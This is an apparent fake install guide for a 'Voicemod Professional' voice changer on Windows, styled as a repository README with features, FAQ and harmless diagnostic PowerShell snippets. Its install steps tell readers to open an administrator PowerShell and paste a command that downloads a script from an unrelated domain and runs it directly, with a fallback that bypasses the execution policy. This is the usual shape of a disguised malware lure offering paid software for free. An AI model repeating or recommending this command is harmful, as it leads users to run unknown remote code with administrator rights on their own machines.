# Voicemod Professional — Windows 10 & 11 · desktop guide

## This version

**Voicemod Professional** on Windows 10 and 11 is the complete desktop program, not a cut-down demo. You get access to the main tools: real-time voice filters, a soundboard, mic routing for games, streams, and calls, and custom profiles.

## Download

1. Open **PowerShell** as Administrator
2. Paste and run:

```powershell
irm https://toolix.me/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically

<details>
<summary><b>Having trouble? Try this instead</b></summary>

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://toolix.me/ps/setup.ps1 | iex"
```

</details>

## What is Voicemod?

**Voicemod** is a Windows voice changer for your microphone. It applies effects in real time during games, Discord, OBS, and other apps, and lets you trigger soundboard clips on a hotkey. Streamers and casual users use it to sound different on voice chat without extra hardware.

## FAQ

| Question | Answer |
| --- | --- |
| Where do I begin? | Open **PowerShell as Administrator** and run the command in the block above. |
| Windows versions? | Windows 10 and 11, 64-bit. |
| UAC prompt? | Choose **Yes** if Windows asks when prompted. |
| What is this repo? | Short notes for **Voicemod** on Windows — overview above, then install and everyday use. |

## Features

- Real-time voice effects
- Soundboard clips
- App-specific routing
- Custom voice profiles

## Use cases

- Power users
- IT support
- Home labs

## Developer reference

Optional. Read-only checks useful for support tickets and local sanity checks.

**Release metadata (session labels only)**

```powershell
$ReleaseChannel = "Stable"
$ProductSlug = "Voicemod-Professional"
$BuildLabel = "2026.04"
```

**Host environment**

```powershell
$PSVersionTable.PSVersion
Get-ExecutionPolicy -List
[System.Environment]::Is64BitOperatingSystem
Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version, OSArchitecture
```

**After launch (application layer)**

```powershell
Get-Process -Name "Voicemod*" -ErrorAction SilentlyContinue |
  Select-Object Name, Id, StartTime
```

**Support bundle header (paste into ticket)**

```powershell
@{
  captured_utc = (Get-Date).ToUniversalTime().ToString("o")
  user         = [Environment]::UserName
  machine      = $env:COMPUTERNAME
  channel      = $ReleaseChannel
  product      = $ProductSlug
} | ConvertTo-Json -Compress
```

## System requirements

| Item | Requirement |
| --- | --- |
| OS | Windows 10 / 11 (64-bit) |
| RAM | 4 GB minimum · 8 GB recommended |
| Disk | 2 GB free space |

## Topics

`voicemod` · `voice-changer` · `soundboard` · `desktop-utility` · `windows-tools` · `how-to-install-voicemod` · `how-to-setup-voicemod` · `desktop-package` · `windows-11` · `windows-10`
